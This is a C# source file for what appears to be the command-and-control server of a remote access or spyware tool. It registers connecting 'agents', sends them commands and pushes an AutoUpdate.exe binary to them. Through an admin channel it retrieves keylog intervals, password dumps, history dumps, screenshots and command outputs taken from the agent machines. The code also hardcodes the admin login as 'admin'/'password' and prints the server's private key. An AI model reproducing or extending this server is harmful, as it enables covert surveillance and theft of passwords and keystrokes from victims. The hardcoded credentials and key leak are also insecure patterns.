using Crypto;
using Google.Protobuf;
using Google.Protobuf.WellKnownTypes;
using HandleCommandProtoBufMSG;
using Network;
using Npgsql;
using Npgsql.PostgresTypes;
using Npgsql.Replication.PgOutput.Messages;
using PostgresUsageClass;
using Serialize_Protobuf_Management;
using System;
using System.Buffers.Text;
using System.Collections.Generic;
using System.ComponentModel.Design;
using System.Data;
using System.Diagnostics.CodeAnalysis;
using System.Diagnostics.Metrics;
using System.Globalization;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection.Metadata;
using System.Reflection.PortableExecutable;
using System.Runtime.Serialization.Json;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using UsingProtobuf;
using static System.Runtime.InteropServices.JavaScript.JSType;

internal class Program
{
    public static string NewstVersion = "V1.1";
    private static string GenerateRandomString()
    {
        Random rand = new Random();
        string str = string.Empty;
        for (int i = 0; i < 32; i++)
        {

            // Generating a random number.
            int randValue = rand.Next(0, 26);

            // Generating random character by converting
            // the random number into character.
            char letter = Convert.ToChar(randValue + 65);

            // Appending the letter to string.
            str = str + letter;
        }
        return str;
    }
    public static Dictionary<string, Net> AgentIDAndItsSocket = new Dictionary<string, Net>();
    public static void AdminManagmentThread()
    {
        string SpecialSessionID = GenerateRandomString();
        Console.WriteLine("Admin Session ID: " + SpecialSessionID);
        ClientRSA clientRSAA = new ClientRSA();
        //clientRSA.MakeFolderForKeys("keys");
        clientRSAA.SetPrivateKeyFromFile("keys/server_private_key.pem");
        Console.WriteLine(clientRSAA.GetPrivateKey());
        Socket socket = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
        socket.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.ReuseAddress, true);
        socket.Bind(new IPEndPoint(0, Protocol.Settings.NetworkSettings.AdministrationPort));
        while (true)
        {
            try
            {
                socket.Listen(1);
                Socket sock = socket.Accept();
                byte[] MSG = new byte[1024];
                int len = sock.Receive(MSG);
                Array.Resize(ref MSG, len);
                MessageFormating MF = new MessageFormating();
                MSG = clientRSAA.DecryptData(MSG);
                Console.WriteLine(Encoding.UTF8.GetString(MSG));
                if (Encoding.UTF8.GetString(MSG) != MF.ConvertToServerReadableMessage(SpecialSessionID))
                {
                    Console.WriteLine("Admin failed to provide correct session ID. Closing connection.");
                    sock.Close();
                }
                else
                {
                    Console.WriteLine("Admin connected.");
                    SymmetricKey symmetricKey = new SymmetricKey(Encoding.UTF8.GetBytes(SpecialSessionID));
                    sock.Send(symmetricKey.Encrypt(Encoding.UTF8.GetBytes("Session ID accepted")));
                    Net net = new Net(sock, symmetricKey);
                    while (true)
                    {
                        if (net.IsOnline())
                        {
                            string login_attempt = net.ReceiveDecryptedMessageToString();
                            if (login_attempt.Contains("LOGIN"))
                            {
                                string[] spliter = login_attempt.Split(Protocol.Delimiters.Program);
                                if (spliter[1] == "admin" && spliter[2] == "password")
                                {
                                    Console.WriteLine("Admin logged in successfully.");
                                    net.SendEncryptedStringToServer("LOGIN_SUCCESS");
                                    break;
                                }
                                else
                                {
                                    Console.WriteLine("Admin login attempt failed. Username " + spliter[1] + " Password " + spliter[2]);
                                    net.SendEncryptedStringToServer("LOGIN_FAILED");
                                }
                            }
                        }
                        else { break; }
                    }
                    PostgresUsage postgres = ManagementDatabaseUsage.SetupConnection();
                    //(int users, int agents) = GetUserAndAgentCount(postgres);
                    //net.SendEncryptedStringToServer("OVERALL_STATUS" + Protocol.Delimiters.Program + NewstVersion + Protocol.Delimiters.Program + users + Protocol.Delimiters.Program + agents);
                    while (true)
                    {
                        if (net.IsOnline()) {
                            string Request = net.ReceiveDecryptedMessageToString();
                            string[] RequestSplited = Request.Split(Protocol.Delimiters.Program);
                            switch (RequestSplited[0])
                            {
                                case "GIVE_STARTUP_INFO":
                                    (int users, int agents) = PostgresAdminManagementUsage.GetUserAndAgentCount(postgres);
                                    net.SendEncryptedStringToServer("OVERALL_STATUS" + Protocol.Delimiters.Program + NewstVersion + Protocol.Delimiters.Program + users + Protocol.Delimiters.Program + agents);
                                    net.SendEncryptedStringToServer(PostgresAdminManagementUsage.GetAllUserAndTheAmoutOfAgentsConnected(postgres));
                                    break;
                                case "GIVE_BASIC_USER_INFO":
                                    net.SendEncryptedLenAndBytesToServer(PostgresAdminManagementUsage.GetBasicInfoById(postgres, RequestSplited[1]));
                                    break;
                                case "GIVE_AGENT_LIST_INFO":
                                    net.SendEncryptedLenAndBytesToServer(PostgresAdminManagementUsage.GetAllAgents(postgres).ToByteArray());
                                    break;
                                case "GIVE_AGENT_INFO":
                                    net.SendEncryptedLenAndBytesToServer(PostgresAdminManagementUsage.GetAgentByComputerId(RequestSplited[1]).ToByteArray());
                                    break;
                                case "GIVE_AGENT_CURRENT_RULE":
                                    net.SendEncryptedLenAndBytesToServer(PostgresAdminManagementUsage.GetLastRule(RequestSplited[1]).ToByteArray());
                                    break;
                                case "GIVE_ALL":
                                    switch (RequestSplited[2])
                                    {
                                        case "MESSAGES":
                                            net.SendEncryptedLenAndBytesToServer(PostgresAdminManagementUsage.GetAllMessages(RequestSplited[1]).ToByteArray());
                                            break;
                                        case "KEYLOG":
                                            net.SendEncryptedLenAndBytesToServer(PostgresAdminManagementUsage.GetAllKeylogIntervals(RequestSplited[1]).ToByteArray());
                                            break;
                                        case "PROCESS":
                                            net.SendEncryptedLenAndBytesToServer(PostgresAdminManagementUsage.GetAllProcessInfo(RequestSplited[1]).ToByteArray());
                                            break;
                                        case "HISTORYDUMP":
                                            net.SendEncryptedLenAndBytesToServer(PostgresAdminManagementUsage.GetAllHistoryDumps(RequestSplited[1]).ToByteArray());
                                            break;
                                        case "PASSWORDDUMP":
                                            net.SendEncryptedLenAndBytesToServer(PostgresAdminManagementUsage.GetAllPasswordDumps(RequestSplited[1]).ToByteArray());
                                            break;
                                        case "SCREENSHOTS":
                                            net.SendEncryptedLenAndBytesToServer(PostgresAdminManagementUsage.GetAllScreenshots(RequestSplited[1]).ToByteArray());
                                            break;
                                        case "COMMANDS":
                                            net.SendEncryptedLenAndBytesToServer(PostgresAdminManagementUsage.GetCommandOutputs(RequestSplited[1]).ToByteArray());
                                            break;

                                    }
                                    break;
                                case "ADD_CONNECTED_COMPUTER":
                                    PostgresAdminManagementUsage.AddComputerToUser(postgres, RequestSplited[1], RequestSplited[2]);
                                    break;
                                case "CHANGE_AGENT_CLIENT_ID":
                                    PostgresAdminManagementUsage.ChangeComputerClientId(postgres, RequestSplited[1], RequestSplited[2]);
                                    break;
                                case "DELETE_MESSAGE":
                                    PostgresAdminManagementUsage.DeleteMessageById(RequestSplited[1], long.Parse(RequestSplited[2]));
                                    break;
                                case "REMOVE_CONNECTED_COMPUTER":
                                    PostgresAdminManagementUsage.DeleteComputerById(postgres, RequestSplited[1], RequestSplited[2]);
                                    break;
                                case "INCOMING_MESSAGE":
                                    int size = int.Parse(net.ReceiveDecryptedMessageToString());
                                    byte[] data = net.ReceiveDecryptedMessageToBytes(size);
                                    switch (RequestSplited[1])
                                    {
                                        case "CHANGE_USER_INFO":
                                            PostgresAdminManagementUsage.ChangeTheUserInfo(postgres, new ChangeUserInfoo(data), RequestSplited[2]);
                                            break;
                                        case "ADD_LAST_RULE":
                                            PostgresAdminManagementUsage.AddRule(RequestSplited[2], new AgentSingleRuleo(data).GetRule());
                                            break;
                                        case "SEND_COMMAND_TO_AGENT":
                                            PostgresAdminManagementUsage.SendCommandToAgent(RequestSplited[2], Encoding.UTF8.GetString(data), AgentIDAndItsSocket);
                                            break;
                                    }
                                    break;
                                default:
                                    Console.WriteLine("Got Invalid Command : " + Request);
                                    break;
                            }
                        }
                        else { break; }
                    }
                }
            }
            catch (Exception ex) {
                Console.WriteLine("Something went wrong with AdminManagement\n" + ex.ToString());
            }
        }
    }


    private static void Main(string[] args)
    {
        Thread t = new Thread(() => AdminManagmentThread());
        t.IsBackground = true;
        t.Start();
        Thread tt = new Thread(() => CheckIfAgentsOnlineThread());
        tt.IsBackground = true;
        tt.Start();
        while (true)
        {
            try
            {
                Socket socket = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
                socket.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.ReuseAddress, true);
                socket.Bind(new IPEndPoint(0, Protocol.Settings.NetworkSettings.DefaultServerPort));
                socket.Listen(1);
                Socket sock = socket.Accept();



                ServerFunction(sock);
                Console.WriteLine("Client Disconnected.");
            }
            catch (Exception ex)
            {
                Console.WriteLine("Something went wrong with ServerFunction\n" + ex.ToString());
            }
        }


        //PostgresUsage postgres = ManagementDatabaseUsage.SetupConnection();
        //if (postgres != null)
        //{
        //    UsingProtobuf.SimpleStringOutputt testing = new SimpleStringOutputt("condition", "action", "this is a test");
        //    Console.WriteLine("The Output -> " + testing.GetOutput());
        //    Console.WriteLine("converting to byte array");
        //    byte[] byteArray = testing.ToByteArray();
        //    Console.WriteLine("Byte array length: " + byteArray.Length);

        //    SimpleStringOutputt simpleString = new SimpleStringOutputt(byteArray);

        //    Console.WriteLine("The Output from byte array -> " + simpleString.GetOutput());

        //    //Console.WriteLine("Username: ");
        //    //string username = Console.ReadLine();
        //    //Console.WriteLine("Password: ");
        //    //string password = Console.ReadLine();
        //    //ManagementDatabaseUsage.CreateNewUser(postgres, username, password);
        //    //string computerID = Console.ReadLine().ToLower();
        //    //ManagementDatabaseUsage.ConnectClientwithComputer(postgres, username, computerID);

        //    //postgres = AgentDatabaseUsage.SetupConnection(computerID);
        //    //Console.WriteLine("What Message you want to add:");
        //    //string msg = Console.ReadLine();
        //    //AgentDatabaseUsage.InsertMessage(postgres, msg);
        //    //AgentDatabaseUsage.PrintAllMessages(postgres);
        //    //Console.WriteLine("Deleting the message you just added...");
        //    //AgentDatabaseUsage.DeleteMessage(postgres, msg);
        //    //AgentDatabaseUsage.PrintAllMessages(postgres);
        //}
    }
    public static void CheckIfAgentsOnlineThread()
    {
        while (true)
        {
            List<string> AgentsToRemove = new List<string>();
            foreach (var agent in AgentIDAndItsSocket)
            {
                if (!agent.Value.IsOnline()) {
                    AgentsToRemove.Add(agent.Key);
                }
            }
            foreach (var agentId in AgentsToRemove)
            {
                AgentIDAndItsSocket.Remove(agentId);
            }
            Thread.Sleep(60000);
        }
    }
    public static void ServerFunction(Socket sock, byte[] oldKey = null)
    {
        string NewstVersion = "V1.1";


        Console.WriteLine("Starting Server..."); // receive any connection
        byte[] key = ClientRSA.ManageAndGetSymmetricKeyExchange(sock);
        if (key != null)
        {
            Net net = new Net(sock, key);

            string MSG = net.ReceiveDecryptedMessageToString();
            Console.WriteLine("Received Message: " + MSG);
            string AgentVersion = MSG.Split("is ")[1];
            Console.WriteLine("Agent Version is: " + AgentVersion);

            if (AgentVersion == NewstVersion)
            {
                net.SendEncryptedStringToServer(Protocol.FunctionalMessages.UpdateProcess.None);
                Console.WriteLine("Agent is up to date.");
                MSG = net.ReceiveDecryptedMessageToString();
                if (MSG == Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.Test)
                {
                    net.SendEncryptedStringToServer("whoami");
                    MSG = net.ReceiveDecryptedMessageToString();
                    if (MSG == Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.Fail)
                    {
                        Console.WriteLine("Agent failed whoami command.");
                        return;
                    }
                    Console.WriteLine("Received whoami output: " + MSG);
                    MSG = net.ReceiveDecryptedMessageToString();
                    if (MSG == Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.WaitToConfirm)
                    {
                        net.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.ServerConfirm);
                        byte[] MsgOrKey = net.ReceiveDecryptedMessageToBytes();
                        try { 
                            MSG = Encoding.UTF8.GetString(MsgOrKey);
                            Console.WriteLine(MSG);
                        }catch {
                            Console.WriteLine("Received old key from Agent for confirmation.");
                        }
                        if (MSG == Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.ReadyForCommand)
                        {
                            Console.WriteLine("Agent is ready for commands.");
                            MSG = net.ReceiveDecryptedMessageToString();
                            if (MSG == Protocol.FunctionalMessages.RuleProcess.AskRules)
                            {
                                Console.WriteLine("Agent is asking for rules.");

                                net.SendEncryptedStringToServer(Protocol.FunctionalMessages.RuleProcess.YesAnswer);
                                PostgresUsage postgres = AgentDatabaseUsage.SetupConnection("wdad1");
                                net.SendEncryptedStringToServer(AgentDatabaseUsage.GetLastRule(postgres));

                                //
                                //  This is for testing purposes
                                //
                                AgentDatabaseUsage.ClearCommandOutputLog(postgres);
                                if (!AgentIDAndItsSocket.ContainsKey("wdad1"))
                                {
                                    AgentIDAndItsSocket.Add("wdad1", net);
                                }
                                else {
                                    AgentIDAndItsSocket.Remove("wdad1");
                                    AgentIDAndItsSocket.Add("wdad1", net);
                                }
                                Functionality.CommandAndReceiveMessagesFromAgent(postgres, net);
                                return;
                            }
                        }
                        else
                        {
                            if (MsgOrKey == oldKey) { 
                                Console.WriteLine("Agent confirmed old key successfully.");
                                net.SendEncryptedStringToServer(Protocol.FunctionalMessages.UpdateProcess.OldKeyConfirm);
                                ServerFunction(sock);
                            }
                            else
                                Console.WriteLine("Agent don't have the old key or the message was wrong");
                            return;
                        }
                    }
                    else
                    {
                        Console.WriteLine("OTHER MESSAGE: " + MSG);
                    }
                }

            }
            else
            {
                Console.WriteLine("Client is outdated. Sending update...");

                if (!Directory.Exists("Versions"))
                {
                    Console.WriteLine("Critical Error: Versions directory not found");
                    net.SendEncryptedStringToServer(Protocol.FunctionalMessages.UpdateProcess.None);
                    return;
                }

                string path = Path.Combine("Versions", NewstVersion, "AutoUpdate.exe");

                if (!File.Exists(path))
                {
                    Console.WriteLine($"Critical Error: Version {NewstVersion} not found at {path}");
                    net.SendEncryptedStringToServer(Protocol.FunctionalMessages.UpdateProcess.None);
                    return;
                }

                try
                {
                    // Send update notification
                    net.SendEncryptedStringToServer(Protocol.FunctionalMessages.UpdateProcess.Update);

                    // Send file info
                    FileInfo fileInfo = new FileInfo(path);
                    string msg = $"{fileInfo.Length}{Protocol.Delimiters.Program}AutoUpdate.exe";
                    net.SendEncryptedStringToServer(msg);

                    Console.WriteLine($"Sending update: {fileInfo.Length / 1024}KB");

                    Thread.Sleep(100);

                    long totalSent = 0;
                    int chunkCount = 0;

                    using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read))
                    {
                        int ChunkSize = 4096 * 100;
                        byte[] buffer = new byte[ChunkSize];
                        int bytesRead;

                        while ((bytesRead = fs.Read(buffer, 0, buffer.Length)) > 0)
                        {
                            chunkCount++;
                            byte[] chunk = new byte[bytesRead];
                            Array.Copy(buffer, chunk, bytesRead);
                            net.SendEncryptedLenAndBytesToServer(chunk);

                            totalSent += bytesRead;

                            if (totalSent % 102400 < ChunkSize)
                            {
                                Console.WriteLine($"Progress: {totalSent / 1024}KB / {fileInfo.Length / 1024}KB sent...");
                            }

                            Thread.Sleep(2);
                        }
                    }
                    
                    Console.WriteLine("Sending EOF marker...");
                    net.SendEncryptedStringToServer("0");

                    Console.WriteLine($"Update sent successfully: {chunkCount} chunks, {totalSent / 1024}KB total");

                    ServerFunction(sock, key);
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"Error sending update: {ex.Message}");
                    Console.WriteLine($"Stack trace: {ex.StackTrace}");
                }
            }
        }
        else
        {
            Console.WriteLine("Key Exchange Failed.");
        }
    }
}